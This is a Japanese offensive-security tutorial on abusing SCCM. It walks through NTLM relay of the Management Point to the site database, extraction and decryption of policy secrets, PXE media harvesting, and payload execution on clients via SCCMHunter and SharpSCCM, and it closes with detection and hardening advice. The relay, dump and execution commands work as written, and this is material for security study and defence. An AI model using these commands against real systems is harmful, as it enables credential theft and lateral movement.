# <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-to-sql--osd-policy-secret-extraction"></span><span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM の悪用：ポリシーのシークレットとクライアント実行

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>要約
**System Center Configuration Manager（SCCM）管理ポイント（MP）** にSMB/RPC経由で認証させ、そのNTLMマシンアカウントを**サイトデータベース（MSSQL）** に**リレー**すると、`smsdbrole_MP` / `smsdbrole_MPUserSvc`の権限を取得できます。これらのロールでは、**オペレーティングシステムの展開（OSD）** ポリシーの blob（ネットワークアクセスアカウントの認証情報、タスクシーケンス変数など）を公開する一連のストアドプロシージャを呼び出せます。blobは16進数でエンコード／暗号化されていますが、**PXEthief**でデコードおよび復号でき、平文のシークレットを取得できます。<sup>[[2]](#references)</sup>

大まかな手順：
1. MPとサイトDBを特定 ↦ 認証不要のHTTPエンドポイント`/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`。
2. 開始`ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`。
3. **PetitPotam**、PrinterBug、DFSCoerceなどを使ってMPに認証を強制する。
4. SOCKSプロキシ経由で、リレーされた **<DOMAIN>\\<MP-host>$** アカウントとして`mssqlclient.py -windows-auth`を使って接続します。
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   （または`MP_GetPolicyBodyAfterAuthorization`）
6. `0xFFFE`のBOMを取り除き、`xxd -r -p`でXMLに変換 → `python3 pxethief.py 7 <hex>`。

`OSDJoinAccount/OSDJoinPassword`、`NetworkAccessUsername/Password`などのシークレットを、PXEやクライアントに触れることなく復元できます。<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. 認証不要のMPエンドポイントを列挙する
MPのISAPI拡張機能**GetAuth.dll**は、認証を必要としないいくつかのパラメーターを公開しています（サイトがPKI専用の場合を除く）。<sup>[[1]](#references)</sup>

| パラメーター | 用途 |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | サイト署名証明書の公開鍵と、*x86* / *x64*の**All Unknown Computers**デバイスのGUIDを返します。 |
| `MPLIST` | サイト内のすべての管理ポイントを一覧表示します。 |
| `SITESIGNCERT` | プライマリサイトの署名証明書を返します（LDAPを使わずにサイトサーバーを特定できます）。 |

後続のDBクエリで**clientID**として使うGUIDを取得します。
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-mp-machine-account-を-mssql-に-relay"></span><span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. MPマシンアカウントをMSSQLにリレーする
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
認証強制が発生すると、次のような表示が出ます。
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-stored-procedures-を介して-osd-policies-を特定する"></span><span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. ストアドプロシージャでOSDポリシーを特定する
SOCKSプロキシ経由で接続します（デフォルトのポートは1080）：<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
**CM_<SiteCode>** DBに切り替えます（3桁のサイトコードを使用します。例：`CM_001`）。

### <span class="translation-source-anchor" id="31--unknown-computer-guidを検索任意"></span><span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  不明なコンピューターのGUIDを検索する（任意）
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--割り当てられたポリシーの一覧表示"></span><span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  割り当て済みポリシーの一覧を表示する
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
各行には、`PolicyAssignmentID`、`Body`（16進数）、`PolicyID`、`PolicyVersion`が含まれます。

次のポリシーに注目します：
* **NAAConfig**  – ネットワークアクセスアカウントの認証情報
* **TS_Sequence** – タスクシーケンス変数（OSDJoinAccount/Password）
* **CollectionSettings** – 実行アカウントが含まれる場合があります

### <span class="translation-source-anchor" id="33-完全な-body-の取得"></span><span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  本文全体を取得する
すでに`PolicyID`と`PolicyVersion`がある場合は、次の方法でclientIDの要件を回避できます：
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> 重要：SSMSで「取得する最大文字数」を65535より大きく設定してください。そうしないと、BLOBが途中で切り詰められます。

---

## <span class="translation-source-anchor" id="4-blobをdecode--decryptする"></span><span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. BLOBをデコードして復号する
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
復元されたシークレットの例：
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. 関連するSQLロールとストアドプロシージャ
リレー後、ログインは次のようにマッピングされます：<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

これらのロールでは多数のEXEC権限が公開されます。この攻撃で使用する主なものは次のとおりです：

| ストアドプロシージャ | 目的 |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | `clientID`に適用されたポリシーを一覧表示します。 |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | ポリシー本文全体を返します。 |
| `MP_GetListOfMPsInSiteOSD` | `MPKEYINFORMATIONMEDIA`の経路で返されます。 |

次の方法で全リストを確認できます：
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXEブートメディアの収集（SharpPXE）
* **UDP/4011でのPXE応答**：PXE用に構成された配布ポイントにPXEブート要求を送信します。proxyDHCPの応答から、`SMSBoot\\x64\\pxe\\variables.dat`（暗号化された構成ファイル）や`SMSBoot\\x64\\pxe\\boot.bcd`などのブートパスと、任意の暗号化キーblobが分かります。<sup>[[4]](#references)</sup>
* **TFTP経由でブート成果物を取得**：返されたパスを使い、認証なしでTFTP経由で`variables.dat`をダウンロードします。このファイルは小さく（数KB）、暗号化されたメディア変数が含まれています。
* **復号またはクラック**：
  - 応答に復号キーが含まれている場合は、**SharpPXE**に渡して`variables.dat`を直接復号します。
  - キーが提供されない場合（PXEメディアがカスタムパスワードで保護されている場合）、SharpPXEはオフライン解析用の**Hashcat互換**の`$sccm$aes128$...`ハッシュを出力します。パスワードを回復した後、ファイルを復号します。
* **復号したXMLを解析**：平文の変数には、SCCMの展開メタデータ（**管理ポイントURL**、**サイトコード**、メディアGUIDなどの識別子）が含まれています。SharpPXEはそれらを解析し、GUID/PFX/サイトのパラメーターがあらかじめ設定された、後続の悪用に使える実行可能な**SharpSCCM**コマンドを出力します。
* **要件**：PXEリスナー（UDP/4011）およびTFTPへのネットワーク到達性のみが必要で、ローカル管理者権限は不要です。

---

## <span class="translation-source-anchor" id="7-detection--hardening"></span><span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. 横展開のためのSCCMクライアント実行

これは**正規の展開権限の悪用**であり、認証不要のSCCM脆弱性ではありません。操作者は、アプリケーションを展開するか、クライアントスクリプトを作成／承認できるロール（またはその権限を持つコンポーネント／アカウントを制御する権限）をすでに保持している必要があります。実行はログオン中のユーザー、または`SYSTEM`として行われるため、侵害されたSCCMコントロールプレーンは影響の大きい横展開手段となります。<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>SCCMHunterを使用したクライアントスクリプト

[SCCMHunter](https://github.com/garrettfoster13/sccmhunter)でサイトサーバーに接続した後、対象をSCCMリソースIDに解決し、そのコンテキストに入り、PowerShellスクリプトを送信します。このツールは、一時的なSCCMスクリプトの作成、承認、実行、結果の取得、削除を行えます。作成者自身によるスクリプトの承認を禁止しているサイトでは、別途承認用の認証情報が必要です。<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

通常のクライアント側のプロセス系譜は`CcmExec.exe -> PowerShell.exe`です。スクリプトが`$env:USERPROFILE`経由で書き込み、結果が`C:\Windows\System32\config\systemprofile`配下に保存される場合、選択された実行コンテキストは`SYSTEM`です。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>SharpSCCMによるアプリケーション展開

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM)では、デバイス向けの一時的なアプリケーション／展開を作成し、コマンド、ローカルパス、またはUNCパスを実行できます。`-s`は`SYSTEM`コンテキストを選択します。これを指定しない場合、`exec`はログオン中のユーザーを既定で使用します。パスは、選択した対象／コンテキストからすでにアクセス可能でなければなりません。<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

アプリケーションの実行では、クライアントスクリプト機能とは異なるプロセス系譜になります。`CcmExec.exe`がポリシーを受信し、`CITaskMgr.dll`を使って非同期のローカルWMI要求を送信します。SCCMプロバイダーをホストしてすでに実行中の`WmiPrvSE.exe`がプロセスを作成します。そのため、`CcmExec.exe -> PowerShell.exe`に限定された検出では、アプリケーション展開による実行を見逃します。<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

要求には`AppDeliveryTypeId`、`Revision`、`ContentPath`、`ActionType`、`UserSid`、`SessionId`が含まれます。`AppProvider.dll`はこれらの入力を読み取り、展開syncletを解決して、`AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`に到達します。その後、`ccmcore.dll`内のSCCMラッパーがプロセスを作成します。これにより、ペイロードの親プロセスとして記録されるのが`CcmExec.exe`ではなく`WmiPrvSE.exe`である理由が説明できます。<sup>[[7]](#references)</sup>

> **リバースエンジニアリングのヒント：** 64ビットのCOM呼び出しが`(**(code **)(*services + 0xc8))(services, ...)`として逆コンパイルされている場合、バイトオフセットをポインターサイズで割ります。`0xc8 / 8 = 25`。`IWbemServices`のスロット25を調べると`ExecMethodAsync`だと分かります。この呼び出しは直ちに戻り、その間にWMIが要求をプロバイダーへ転送します。<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>アプリケーションとパッケージの実行をハンティングする

親プロセス名だけに頼るのではなく、**モジュールの読み込みとプロセスの作成を関連付けます**。Sysmon のイメージ読み込みテレメトリを有効にし、`WmiPrvSE.exe` のうち `C:\Windows\CCM\AppProvider.dll` を読み込むインスタンスを見つけます。次に、そのプロセスの `ProcessGuid` を、`ParentProcessGuid` が一致する後続のプロセス作成イベントに結合します。エンドポイント間で子プロセスのイメージとコマンドラインをグループ化します。ごく少数のクライアントでしか見られないペイロードは、一般的な展開ランチャーより優先して調査する価値があります。希少性はヒューリスティックであり、証拠ではありません。正当な単発展開も存在し、攻撃者が広範囲に展開する可能性もあります。<sup>[[7]](#references)</sup>

ベースライン作成時は、次の死角を考慮してください。<sup>[[7]](#references)</sup>

- x86 アプリケーションでは、アプリケーションの直接の子プロセスではなく `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` が生成される場合があります。
- **パッケージ**の展開では、`WmiPrvSE.exe` が完全にスキップされる場合があります：`CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`。
- アプリケーションの展開で、意図的に PowerShell を起動することもあり、その場合は `WmiPrvSE.exe -> PowerShell.exe` が生成されます。PowerShell Script Block Logging（イベント ID `4104`）は、スクリプトの内容を復元するうえで引き続き有用です。

クライアントでは、アプリケーションのインストール／アンインストールの適用状況の詳細を得るために、`C:\Windows\CCM\Logs\AppEnforce.log` を収集します。一方、`execmgr.log` にはパッケージとタスク シーケンスが記録されるため、アプリケーションとパッケージの両方の展開経路をハンティングする場合は、両方を取り込みます。<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. 検知と強化
1. **MP へのログインを監視する** – MP のコンピューター アカウントが、そのホスト以外の IP からログインした場合は、中継攻撃の可能性があります。<sup>[[1]](#references)</sup>
2. サイト データベースで**認証の拡張保護（EPA）** を有効にします（`PREVENT-14`）。
3. 未使用の NTLM を無効にし、SMB 署名を強制して、RPC を制限します（
   `PetitPotam`／`PrinterBug`への対策と同じです）。
4. IPSec／相互 TLS を使用して、MP と DB 間の通信を強化します。
5. **PXE の公開範囲を制限する** – UDP/4011 と TFTP を信頼できる VLAN に限定し、PXE パスワードを必須にして、TFTP による `SMSBoot\\*\\pxe\\variables.dat` のダウンロードを検知します。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>関連項目
* NTLM リレーの基礎：
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* MSSQL の悪用と侵害後の活動：
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料
- [1] [マネージャーと話をさせてくれ：Management Point Relay による機密情報の窃取](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [設定ミス管理 – ELEVATE-4およびELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [SCCM アプリケーション実行の解明](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync メソッド](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [ログファイルの参照 - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
